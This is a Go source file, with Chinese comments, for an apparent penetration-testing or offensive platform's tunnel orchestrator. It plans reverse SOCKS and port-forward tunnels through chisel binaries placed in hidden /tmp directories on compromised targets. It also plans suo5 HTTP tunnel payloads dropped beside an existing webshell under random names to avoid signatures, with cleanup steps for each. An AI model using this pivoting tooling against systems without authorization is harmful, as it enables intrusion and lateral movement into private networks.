// Package tunnel 是多层代理隧道的编排子系统（移植自 ARTEX 0.4.8，P1 最小范围）。
//
// 设计原则：
//   - 部署参数完整持久化（Plan 整体进 tunnels.deploy_params），teardown/重拉
//     不依赖内存状态；
//   - 目标侧进程、平台侧进程、远端文件全部记账；失败按层回滚；
//   - 只有隧道内决定性拨测（经 socks 真实 CONNECT）通过才标 alive——入口
//     监听成功 ≠ 隧道可承载。
//
// 适配器：chisel（目标可出网，反向 socks/portfwd）与 suo5（目标无出网，
// HTTP 隧道，仅 socks）。两者的计划/部署/验证/回收共用本包骨架。
package tunnel

import (
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net"
	"net/url"
	"os"
	"path"
	"path/filepath"
	"strconv"
	"strings"
)

// 隧道类型与适配器。
const (
	KindSocks     = "socks"
	KindPortfwd   = "portfwd"
	AdapterChisel = "chisel"
	AdapterSuo5   = "suo5"
)

// 隧道状态（与 db.Tunnel* 常量保持一致）。
const (
	StateDeploying = "deploying"
	StateAlive     = "alive"
	StateError     = "error"
	StateStopped   = "stopped"
)

// DefaultPortRange 是平台侧隧道端口池默认值（settings tunnel_port_range 可覆盖）。
const DefaultPortRange = "20000-21000"

// ParsePortRange 解析 "min-max" 端口池。纯函数。
func ParsePortRange(s string) (min, max int, err error) {
	s = strings.TrimSpace(s)
	if s == "" {
		s = DefaultPortRange
	}
	a, b, ok := strings.Cut(s, "-")
	if !ok {
		return 0, 0, fmt.Errorf("端口池格式应为 min-max（如 %s），实际 %q", DefaultPortRange, s)
	}
	min, err1 := strconv.Atoi(strings.TrimSpace(a))
	max, err2 := strconv.Atoi(strings.TrimSpace(b))
	if err1 != nil || err2 != nil || min <= 0 || max > 65535 || min > max {
		return 0, 0, fmt.Errorf("非法端口池 %q（需 1-65535 且 min<=max）", s)
	}
	return min, max, nil
}

// AllocatePort 从端口池 [min,max] 挑一个既不在 used 集合、又能真实绑定成功的端口。
// canListen 注入真实绑定检查（生产用 net.Listen 试绑；测试用纯函数）。纯逻辑可测。
func AllocatePort(min, max int, used map[int]bool, canListen func(port int) bool) (int, error) {
	for p := min; p <= max; p++ {
		if used[p] {
			continue
		}
		if canListen != nil && !canListen(p) {
			continue
		}
		return p, nil
	}
	return 0, fmt.Errorf("端口池 %d-%d 无可用端口", min, max)
}

// Plan 是完整部署计划 = deploy_params 持久化内容。所有进程/文件台账字段
// 都回写进来，保证 teardown 与重拉不丢参数。
type Plan struct {
	Kind         string   `json:"kind"`           // socks | portfwd
	Adapter      string   `json:"adapter"`        // chisel | suo5
	TaskID       int64    `json:"task_id"`        // 归属任务
	ViaSessionID int64    `json:"via_session_id"` // 经哪个立足点部署
	ListenHost   string   `json:"listen_host"`    // 平台侧监听绑定地址
	ListenPort   int      `json:"listen_port"`    // 平台侧监听端口（目标回连口）
	SocksPort    int      `json:"socks_port,omitempty"`
	LocalPort    int      `json:"local_port,omitempty"`
	TargetHost   string   `json:"target_host,omitempty"`
	TargetPort   int      `json:"target_port,omitempty"`
	PlatformAddr string   `json:"platform_addr"` // 目标回连地址 host:port
	AuthUser     string   `json:"auth_user"`
	AuthPass     string   `json:"auth_pass"`
	AuthFile     string   `json:"auth_file"`
	ServerArgs   []string `json:"server_args"`
	ServerPID    int      `json:"server_pid,omitempty"`
	ServerLog    string   `json:"server_log"`
	RemoteDir    string   `json:"remote_dir"`
	RemoteBin    string   `json:"remote_bin"`
	RemoteLog    string   `json:"remote_log"`
	RemotePID    int      `json:"remote_pid,omitempty"`
	VerifyAddr   string   `json:"verify_addr,omitempty"`
	ClientArgs   []string `json:"client_args"`
	// DownloadURL 非空时目标侧用 curl/wget 下载二进制；空则平台经会话上传。
	DownloadURL string `json:"download_url,omitempty"`
	// suo5 适配器字段。
	ShellURL    string `json:"shell_url,omitempty"`    // 立足点 webshell URL
	SessionKind string `json:"session_kind,omitempty"` // 会话类型（决定 payload 语言）
	PayloadFile string `json:"payload_file,omitempty"` // 平台侧 payload 本地路径
	PayloadName string `json:"payload_name,omitempty"` // 目标侧随机文件名
	PayloadPath string `json:"payload_path,omitempty"` // 目标侧绝对路径（部署时由 pwd 得出）
	PayloadURL  string `json:"payload_url,omitempty"`  // payload 的 Web URL（--auth 上游）
}

// PlanOpts 是 chisel 计划生成输入。端口分配所需的占用集合与绑定检查由调用方
// 注入，保持组装逻辑纯函数可测。
type PlanOpts struct {
	TaskID       int64
	ViaSessionID int64
	ListenHost   string // 空 = 0.0.0.0
	CallbackHost string // 目标回连平台用的主机地址
	TargetHost   string // portfwd 必填
	TargetPort   int    // portfwd 必填
	VerifyAddr   string // socks 决定性验证目标
	PortMin      int
	PortMax      int
	UsedPorts    map[int]bool
	CanListen    func(port int) bool
	DataDir      string // 平台侧隧道工作目录（authfile/日志）
}

// Suo5PlanOpts 是 suo5 计划生成输入。
type Suo5PlanOpts struct {
	TaskID       int64
	ViaSessionID int64
	ShellURL     string // 立足点 webshell URL（payload 写同目录）
	SessionKind  string // sess.Kind()
	PayloadFile  string // 平台侧 payload 本地文件（空则由 SelectSuo5Payload 选）
	PayloadName  string // 远端 payload 文件名（空则取本地 basename）
	VerifyAddr   string // 空则取 ShellURL 的 host:port
	PortMin      int
	PortMax      int
	UsedPorts    map[int]bool
	CanListen    func(port int) bool
	DataDir      string
}

func newAuth() (user, pass string, err error) {
	b := make([]byte, 16)
	if _, err = rand.Read(b); err != nil {
		return "", "", fmt.Errorf("auth token 生成失败: %w", err)
	}
	return "kaiyang", hex.EncodeToString(b), nil
}

func randTag() (string, error) {
	b := make([]byte, 4)
	if _, err := rand.Read(b); err != nil {
		return "", err
	}
	return hex.EncodeToString(b), nil
}

func (o *PlanOpts) base(kind string) (*Plan, error) {
	user, pass, err := newAuth()
	if err != nil {
		return nil, err
	}
	tag, err := randTag()
	if err != nil {
		return nil, err
	}
	listenHost := strings.TrimSpace(o.ListenHost)
	if listenHost == "" {
		listenHost = "0.0.0.0"
	}
	listenPort, err := AllocatePort(o.PortMin, o.PortMax, o.UsedPorts, o.CanListen)
	if err != nil {
		return nil, err
	}
	if o.UsedPorts == nil {
		o.UsedPorts = map[int]bool{}
	}
	o.UsedPorts[listenPort] = true
	dir := o.DataDir
	return &Plan{
		Kind:         kind,
		Adapter:      AdapterChisel,
		TaskID:       o.TaskID,
		ViaSessionID: o.ViaSessionID,
		ListenHost:   listenHost,
		ListenPort:   listenPort,
		PlatformAddr: net.JoinHostPort(o.CallbackHost, strconv.Itoa(listenPort)),
		AuthUser:     user,
		AuthPass:     pass,
		AuthFile:     dir + "/chisel-" + tag + ".authfile",
		ServerLog:    dir + "/chisel-" + tag + ".server.log",
		RemoteDir:    "/tmp/.kaiyang-" + tag,
		RemoteBin:    "/tmp/.kaiyang-" + tag + "/ch",
		RemoteLog:    "/tmp/.kaiyang-" + tag + "/run.log",
		VerifyAddr:   o.VerifyAddr,
	}, nil
}

// assemble 补齐 server/client 命令行。server 经 --authfile 鉴权（auth 不进
// ps）；client 经 AUTH 环境变量鉴权（见 deploy.go），ClientArgs 不含 auth。
func (p *Plan) assemble(remoteSpec string) {
	p.ServerArgs = []string{
		"server",
		"--host", p.ListenHost,
		"-p", strconv.Itoa(p.ListenPort),
		"--reverse",
		"--authfile", p.AuthFile,
	}
	p.ClientArgs = []string{
		"client",
		"--keepalive", "10s", // chisel 选项必须先于 server/remote
		"http://" + p.PlatformAddr,
		remoteSpec,
	}
}

// PlanSocks 生成反向 socks 计划：平台回环 127.0.0.1:SocksPort 是 socks5 入口。
func PlanSocks(o *PlanOpts) (*Plan, error) {
	if strings.TrimSpace(o.CallbackHost) == "" {
		return nil, fmt.Errorf("callback_host 必填（目标回连平台用）")
	}
	p, err := o.base(KindSocks)
	if err != nil {
		return nil, err
	}
	socksPort, err := AllocatePort(o.PortMin, o.PortMax, o.UsedPorts, o.CanListen)
	if err != nil {
		return nil, err
	}
	o.UsedPorts[socksPort] = true
	p.SocksPort = socksPort
	p.assemble("R:127.0.0.1:" + strconv.Itoa(socksPort) + ":socks")
	return p, nil
}

// PlanPortfwd 生成反向单端口转发计划：平台回环 127.0.0.1:LocalPort →
// 目标侧 TargetHost:TargetPort。
func PlanPortfwd(o *PlanOpts) (*Plan, error) {
	if strings.TrimSpace(o.CallbackHost) == "" {
		return nil, fmt.Errorf("callback_host 必填（目标回连平台用）")
	}
	if strings.TrimSpace(o.TargetHost) == "" || o.TargetPort <= 0 {
		return nil, fmt.Errorf("portfwd 需要 target_host 与 target_port")
	}
	p, err := o.base(KindPortfwd)
	if err != nil {
		return nil, err
	}
	localPort, err := AllocatePort(o.PortMin, o.PortMax, o.UsedPorts, o.CanListen)
	if err != nil {
		return nil, err
	}
	o.UsedPorts[localPort] = true
	p.LocalPort = localPort
	p.TargetHost = o.TargetHost
	p.TargetPort = o.TargetPort
	p.assemble("R:127.0.0.1:" + strconv.Itoa(localPort) + ":" +
		net.JoinHostPort(o.TargetHost, strconv.Itoa(o.TargetPort)))
	return p, nil
}

// Suo5Lang 把会话类型归一化为 suo5 payload 语言：php / jsp / aspx。纯函数。
// http_phpcmd（命令马）与 http_phpenc（传输加密马）目标侧仍执行 PHP。
func Suo5Lang(kind string) string {
	s := strings.ToLower(strings.TrimSpace(kind))
	s = strings.TrimPrefix(s, "http_")
	s = strings.TrimSuffix(s, "enc")
	s = strings.TrimSuffix(s, "cmd")
	switch s {
	case "php", "jsp", "aspx":
		return s
	}
	return ""
}

// Suo5PayloadFile 按会话类型返回默认 payload 文件名（suo5.php/jsp/aspx）。纯函数。
func Suo5PayloadFile(kind string) (string, error) {
	lang := Suo5Lang(kind)
	if lang == "" {
		return "", fmt.Errorf("会话类型 %q 无对应 suo5 payload（支持 php/phpcmd/phpenc/jsp/jspenc/aspx）", kind)
	}
	return "suo5." + lang, nil
}

// Suo5Args 组装 suo5 CLI 参数（-t 上游 payload URL，-l 平台回环 socks，
// --auth 必启用）。口令只随命令行与 deploy_params 持久化；入口绑 127.0.0.1。纯函数。
func Suo5Args(payloadURL string, port int, user, pass string) []string {
	return []string{
		"-t", payloadURL,
		"-l", "127.0.0.1:" + strconv.Itoa(port),
		"--auth", user + ":" + pass,
	}
}

// Suo5PayloadURL 由 webshell URL 换文件名得 payload URL（同目录），清空查询串。纯函数。
func Suo5PayloadURL(shellURL, name string) (string, error) {
	u, err := url.Parse(shellURL)
	if err != nil || u.Scheme == "" || u.Host == "" {
		return "", fmt.Errorf("非法 shell_url %q", shellURL)
	}
	dir := path.Dir(u.Path)
	if dir == "." || dir == "" {
		dir = "/"
	}
	u.Path = path.Join(dir, name)
	u.RawQuery = ""
	u.Fragment = ""
	return u.String(), nil
}

// PlanSuo5 生成 suo5 HTTP 隧道计划：payload 与 webshell 同目录，平台侧
// 起 suo5 客户端，平台回环 127.0.0.1:SocksPort 为带鉴权的 socks5 入口。
// SessionKind 决定默认 payload 语言；PayloadFile 为空时部署阶段再从
// payloads 目录按语言选择。
func PlanSuo5(o *Suo5PlanOpts) (*Plan, error) {
	if strings.TrimSpace(o.ShellURL) == "" {
		return nil, fmt.Errorf("suo5 需要 shell_url（立足点 webshell 地址）")
	}
	u, err := url.Parse(o.ShellURL)
	if err != nil || u.Scheme == "" || u.Host == "" {
		return nil, fmt.Errorf("非法 shell_url %q", o.ShellURL)
	}
	sessionKind := strings.TrimSpace(o.SessionKind)
	payloadFile := strings.TrimSpace(o.PayloadFile)
	payloadName := strings.TrimSpace(o.PayloadName)
	ext := filepath.Ext(payloadName)
	if ext == "" && payloadFile != "" {
		ext = filepath.Ext(payloadFile)
	}
	if ext == "" {
		def, derr := Suo5PayloadFile(sessionKind)
		if derr != nil {
			return nil, fmt.Errorf("suo5 需要 payload_name/payload_file，或可识别的 session_kind: %w", derr)
		}
		ext = filepath.Ext(def)
	}
	user, pass, err := newAuth()
	if err != nil {
		return nil, err
	}
	tag, err := randTag()
	if err != nil {
		return nil, err
	}
	socksPort, err := AllocatePort(o.PortMin, o.PortMax, o.UsedPorts, o.CanListen)
	if err != nil {
		return nil, err
	}
	if o.UsedPorts == nil {
		o.UsedPorts = map[int]bool{}
	}
	o.UsedPorts[socksPort] = true

	if payloadName == "" {
		payloadName = payloadFile
		if payloadName != "" {
			payloadName = filepath.Base(payloadName)
		}
	}
	if payloadName == "" {
		// 随机名，不落 suo5 特征前缀。
		payloadName = tag + ext
	} else if filepath.Ext(payloadName) == "" {
		payloadName += ext
	}
	payloadURL, err := Suo5PayloadURL(o.ShellURL, payloadName)
	if err != nil {
		return nil, err
	}

	verify := strings.TrimSpace(o.VerifyAddr)
	if verify == "" {
		port := u.Port()
		if port == "" {
			if strings.EqualFold(u.Scheme, "https") {
				port = "443"
			} else {
				port = "80"
			}
		}
		verify = net.JoinHostPort(u.Hostname(), port)
	}
	entry := net.JoinHostPort("127.0.0.1", strconv.Itoa(socksPort))
	p := &Plan{
		Kind:         KindSocks,
		Adapter:      AdapterSuo5,
		TaskID:       o.TaskID,
		ViaSessionID: o.ViaSessionID,
		ListenHost:   "127.0.0.1",
		ListenPort:   socksPort,
		SocksPort:    socksPort,
		PlatformAddr: entry,
		AuthUser:     user,
		AuthPass:     pass,
		ServerLog:    o.DataDir + "/suo5-" + tag + ".log",
		VerifyAddr:   verify,
		ShellURL:     o.ShellURL,
		SessionKind:  sessionKind,
		PayloadFile:  payloadFile,
		PayloadName:  payloadName,
		PayloadURL:   payloadURL,
	}
	p.ServerArgs = Suo5Args(p.PayloadURL, socksPort, user, pass)
	return p, nil
}

// SelectSuo5Payload 从 payloads 目录按会话语言挑载荷（suo5.php/jsp/aspx）。
// 语言明确时不回退到其他语言（避免把 aspx 投给 PHP 目标）；语言未知时回退
// 目录中首个普通文件，供显式指定 payload 的调用方使用。
func SelectSuo5Payload(dir, kind string) (file, name string, err error) {
	if strings.TrimSpace(dir) == "" {
		return "", "", fmt.Errorf("未配置 suo5 payloads 目录：设置 settings tunnel_suo5_payloads_dir（或 KAIYANG_SUO5_PAYLOADS_DIR / 放入 data/tools/suo5-payloads）后重试")
	}
	entries, err := os.ReadDir(dir)
	if err != nil {
		return "", "", fmt.Errorf("读取 suo5 payloads 目录 %s 失败: %w", dir, err)
	}
	lang := Suo5Lang(kind)
	fallback := ""
	fallbackPath := ""
	names := make([]string, 0, len(entries))
	for _, e := range entries {
		if e.IsDir() {
			continue
		}
		n := e.Name()
		full := filepath.Join(dir, n)
		names = append(names, n)
		if fallback == "" {
			fallback, fallbackPath = n, full
		}
		if lang != "" && strings.EqualFold(filepath.Ext(n), "."+lang) {
			return full, n, nil
		}
	}
	if lang != "" {
		return "", "", fmt.Errorf("suo5 payloads 目录 %s 中没有 .%s 载荷（会话类型 %q；可用文件: %s）",
			dir, lang, kind, strings.Join(names, ", "))
	}
	if fallback != "" {
		return fallbackPath, fallback, nil
	}
	return "", "", fmt.Errorf("suo5 payloads 目录 %s 中没有可用载荷文件（需要 suo5.php/jsp/aspx）", dir)
}

// AuthfileContent 是 chisel --authfile 内容：JSON users 映射
// {"user:pass":["允许的 remote 模式"]}，不是裸 user:pass 文本。
func (p *Plan) AuthfileContent() string {
	b, _ := json.Marshal(map[string][]string{
		p.AuthUser + ":" + p.AuthPass: {".*"},
	})
	return string(b) + "\n"
}

// RollbackStep 描述一层回滚动作。
type RollbackStep struct {
	Layer  string `json:"layer"`
	Action string `json:"action"`
	Detail string `json:"detail"`
}

// RollbackSteps 返回完整回滚序列（纯函数）。实际执行按失败深度截断。
func (p *Plan) RollbackSteps() []RollbackStep {
	if p.Adapter == AdapterSuo5 {
		return []RollbackStep{
			{Layer: "remote_payload", Action: "rm", Detail: "经会话删除目标侧 payload " + p.PayloadPath},
			{Layer: "cli_process", Action: "kill", Detail: fmt.Sprintf("杀平台侧 suo5 CLI pid %d", p.ServerPID)},
			{Layer: "server_log", Action: "rm", Detail: "删除平台侧日志 " + p.ServerLog},
		}
	}
	return []RollbackStep{
		{Layer: "remote_process", Action: "kill", Detail: fmt.Sprintf("经会话 kill 目标侧 pid %d（kill -0 + /proc/<pid>/cmdline 核对 %s）", p.RemotePID, p.RemoteBin)},
		{Layer: "remote_files", Action: "rm", Detail: "经会话 rm -rf " + p.RemoteDir},
		{Layer: "server_process", Action: "kill", Detail: fmt.Sprintf("杀平台侧隧道进程 pid %d", p.ServerPID)},
		{Layer: "authfile", Action: "rm", Detail: "删除平台侧 authfile " + p.AuthFile},
	}
}

// EntryAddr 是平台回环上的隧道入口（socks5 或转发口）。
func (p *Plan) EntryAddr() string {
	port := p.SocksPort
	if p.Kind == KindPortfwd {
		port = p.LocalPort
	}
	return net.JoinHostPort("127.0.0.1", strconv.Itoa(port))
}
